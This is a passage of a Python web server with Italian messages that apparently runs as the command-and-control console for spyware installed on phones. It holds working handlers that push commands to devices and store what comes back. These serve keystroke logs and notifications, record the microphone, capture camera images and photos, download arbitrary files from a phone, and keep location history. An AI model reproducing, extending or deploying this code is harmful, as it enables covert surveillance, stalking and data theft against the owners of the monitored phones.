                    _last_save[0] = 0
                    _last_save[1] = time.time()
                    _save_devices()
            end = time.time() + min(float(qs.get("wait", ["20"])[0] or 20), 30)
            lines = []
            with lock:
                while time.time() < end:
                    if d["queue"]:
                        break
                    d["cond"].wait(1.0)
                while d["queue"]:
                    it = d["queue"].pop(0)
                    lines.append("%d %s" % (it["id"], it["payload"]))
            return self._send(200, "\n".join(lines))

        if p == "/a/res":
            sid = qs.get("sid", [""])[0]
            cid = int(qs.get("id", ["0"])[0] or 0)
            ok = qs.get("ok", ["1"])[0] == "1"
            n = int(self.headers.get("Content-Length", "0") or 0)
            body = self.rfile.read(n) if n else b""
            if body[:1].isdigit():
                head, _, rest = body.partition(b"\n")
                try:
                    size = int(head)
                    if size <= len(rest):
                        body = rest[:size]
                except ValueError:
                    pass
            d = dev(sid)
            print("RES", sid, cid, ok, len(body), flush=True)
            with lock:
                d["results"][cid] = {"ok": ok, "body": body}
                d["cond"].notify_all()
            return self._send(200, "ok")

        if p == "/api/keys":
            sid = qs.get("sid", [""])[0]
            safe = "".join(c for c in sid if c.isalnum() or c in "-_") or "kb"
            try:
                with open("/home/briglia/iosapp/keystrokes/%s.txt" % safe, "r", encoding="utf-8") as f:
                    return self._send(200, "\n".join(f.read().splitlines()[-200:]), "text/plain")
            except Exception:
                return self._send(200, "", "text/plain")
        if p == "/api/notifs":
            sid = qs.get("sid", [""])[0]
            safe = "".join(c for c in sid if c.isalnum() or c in "._-") or "dev"
            try:
                with open(os.path.join(NOTIF, safe + ".txt"), "r", encoding="utf-8") as f:
                    return self._send(200, "\n".join(f.read().splitlines()[-150:]), "text/plain")
            except Exception:
                return self._send(200, "", "text/plain")
        if p == "/api/crashlog":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            try:
                with open("/home/briglia/iosapp/crashlog.txt", "r") as f:
                    return self._send(200, f.read()[-4000:], "text/plain")
            except Exception:
                return self._send(200, "(nessun crash registrato)", "text/plain")
        if p == "/api/rename":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            sid = qs.get("sid", [""])[0]
            nm = (qs.get("name", [""])[0] or "").strip()[:40]
            with lock:
                d = devices.get(sid)
                if d is None:
                    return self._send(404, "no")
                d["label"] = nm
            _save_devices()
            return self._send(200, json.dumps({"ok": True, "label": nm}), "application/json")

        if p == "/api/devices":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            out = []
            now = time.time()
            with lock:
                for sid, d in devices.items():
                    if not d.get("last"):
                        continue
                    batt = ""
                    m = [l for l in (d.get("info") or "").split("\n") if l.startswith("Batteria")]
                    if m:
                        batt = m[-1].split(":", 1)[-1].strip()
                    out.append({"sid": sid, "name": (d.get("label") or (sid.split("-")[0][:12] + " " + sid[-4:])),
                                "label": d.get("label", ""), "ago": int(now - d["last"]), "batt": batt,
                                "build": d.get("build"), "last": d["last"]})

            out.sort(key=lambda x: (0 if x["ago"] < 30 else 1, x["ago"]))
            for x in out:
                x.pop("last", None)
            return self._send(200, json.dumps({"devices": out}), "application/json")

        if p == "/api/remove":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            sid = qs.get("sid", [""])[0]
            with lock:
                devices.pop(sid, None)
            _save_devices()
            return self._send(200, "ok")

        if p in ("/api/audiodel", "/api/audiodelall"):
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            h = _load_hist()
            keep = []
            removed = 0
            sid = qs.get("sid", [""])[0]
            name = qs.get("name", [""])[0]
            for a in h.get("audio", []):
                hit = (p == "/api/audiodelall" and (not sid or a.get("sid") == sid)) or \
                      (p == "/api/audiodel" and a.get("name") == name)
                if hit:
                    fp = os.path.join(MEDIA, os.path.basename(a.get("name", "")))
                    try:
                        if os.path.exists(fp):
                            os.remove(fp)
                        removed += 1
                    except Exception:
                        pass
                else:
                    keep.append(a)
            h["audio"] = keep
            _save_hist(h)
            return self._send(200, json.dumps({"ok": True, "rimosse": removed}), "application/json")

        if p == "/api/revgeo":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            lat = qs.get("lat", [""])[0]; lon = qs.get("lon", [""])[0]
            key = lat[:7] + "_" + lon[:7]
            cachef = os.path.join(CACHE, "geo_" + key.replace(".", "p") + ".txt")
            if os.path.exists(cachef):
                with open(cachef) as f:
                    return self._send(200, f.read(), "text/plain; charset=utf-8")
            try:
                u2 = "https://nominatim.openstreetmap.org/reverse?format=json&lat=%s&lon=%s&zoom=18&accept-language=it" % (lat, lon)
                req2 = urllib.request.Request(u2, headers={"User-Agent": "Archivio/1.0"})
                j = _json.loads(urllib.request.urlopen(req2, timeout=8).read())
                txt = j.get("display_name", "")
            except Exception:
                txt = ""
            if txt:
                try:
                    with open(cachef, "w") as f:
                        f.write(txt)
                except Exception:
                    pass
            return self._send(200, txt, "text/plain; charset=utf-8")

        if p == "/api/history":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            h = _load_hist()
            only = qs.get("sid", [""])[0]
            if only:
                h["points"] = [x for x in h["points"] if x.get("sid") == only]
                h["audio"] = [x for x in h["audio"] if x.get("sid") == only]
            return self._send(200, _json.dumps(h), "application/json")

        if p == "/api/getfile":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            sid = qs.get("sid", [""])[0]
            fpath = qs.get("path", [""])[0]
            r = push(sid, "get\t" + fpath, timeout=60)
            if r is None:
                return self._send(200, "nessuna risposta")
            b = r["body"]
            if b[:8] == b"errore: ":
                return self._send(200, b.decode("utf-8", "replace"))
            return self._send(200, b, "application/octet-stream")

        if p == "/api/cmd":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            sid = qs.get("sid", [""])[0]
            c = qs.get("c", [""])[0]
            if "\\t" in c:
                c = c.replace("\\t", "\t")
            if not sid or not c:
                return self._send(200, json.dumps({"ok": False, "err": "parametri mancanti"}), "application/json")
            # timeout proporzionale alla durata richiesta (mic\t90 -> 90s + margine)
            to = 45
            if c.startswith("mic\t"):
                try:
                    to = int(float(c.split("\t")[1])) + 25
                except Exception:
                    to = 45
            r = push(sid, c, timeout=to)
            if r is None:
                return self._send(200, json.dumps({"ok": False, "err": "nessuna risposta dal telefono"}), "application/json")
            body = r["body"]
            head = c.split("\t")[0]
            try:
                m = __import__("re").search(rb"build=(\d+)", body)
                if m:
                    dev(sid)["build"] = int(m.group(1))
            except Exception:
                pass
            if body[:8] == b"errore: ":
                return self._send(200, json.dumps({"ok": False, "err": body.decode("utf-8", "replace")}), "application/json")
            if head in ("mic", "cam", "photo") and body:
                if body[:4] == b"RIFF":
                    ext = "wav"
                elif head == "mic":
                    ext = "m4a"
                else:
                    ext = "jpg"
                name = "%s_%d.%s" % (head, int(time.time()), ext)
                path = os.path.join(MEDIA, name)
                with open(path, "wb") as f:
                    f.write(body)
                # l'audio non compresso non tutti i browser lo riproducono: converti in m4a
                if ext == "wav":
                    m4a = path[:-4] + ".m4a"
                    try:
                        import subprocess
                        subprocess.run(["ffmpeg", "-y", "-v", "error", "-i", path,
                                        "-c:a", "aac", "-b:a", "96k", m4a], timeout=25)
                        if os.path.exists(m4a) and os.path.getsize(m4a) > 0:
                            name = os.path.basename(m4a)
                    except Exception:
                        pass
                if head == "mic":
                    save_audio(sid, name, time.time())
                d = dev(sid)
                with lock:
                    d["media"].append(name)
                return self._send(200, json.dumps({"ok": r["ok"], "url": "/media/" + name}), "application/json")
            text = body.decode("utf-8", "replace")
            d = dev(sid)
            if head == "info":
                with lock:
                    d["info"] = text
                    _save_devices()
            if head == "loc":
                with lock:
                    d["loc"] = text
                    _save_devices()
                    d["history"].append(text)
            return self._send(200, json.dumps({"ok": r["ok"], "text": text[:40000]}), "application/json")

        if p == "/api/photo":
            if qs.get("k", [""])[0] != TOKEN:
                return self._send(403, "no")
            sid = qs.get("sid", [""])[0]
            aid = qs.get("id", [""])[0]
            size = qs.get("s", ["1600"])[0]
            import hashlib
            key = hashlib.md5((aid + "_" + size).encode()).hexdigest()
            cached = os.path.join(CACHE, key + ".jpg")
            if os.path.exists(cached):
                with open(cached, "rb") as f:
                    return self._send(200, f.read(), "image/jpeg")
            r = push(sid, "photo\t" + aid + "\t" + size, timeout=50)
            if r is None or not r["body"] or r["body"][:8] == b"errore: ":
                return self._send(404, "no")
            try:
                with open(cached, "wb") as f:
                    f.write(r["body"])
            except Exception:
                pass
            return self._send(200, r["body"], "image/jpeg")

        if p.startswith("/media/"):
            name = os.path.basename(p)
            path = os.path.join(MEDIA, name)
            if not os.path.exists(path):
                return self._send(404, "no")
            ctype = "audio/mp4" if name.endswith(".m4a") else ("audio/wav" if name.endswith(".wav") else "image/jpeg")
            with open(path, "rb") as f:
                return self._send(200, f.read(), ctype)

        return self._send(404, "not found")


if __name__ == "__main__":
    _load_devices()
    print("console su http://0.0.0.0:%d/?k=%s" % (PORT, TOKEN))
    ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()
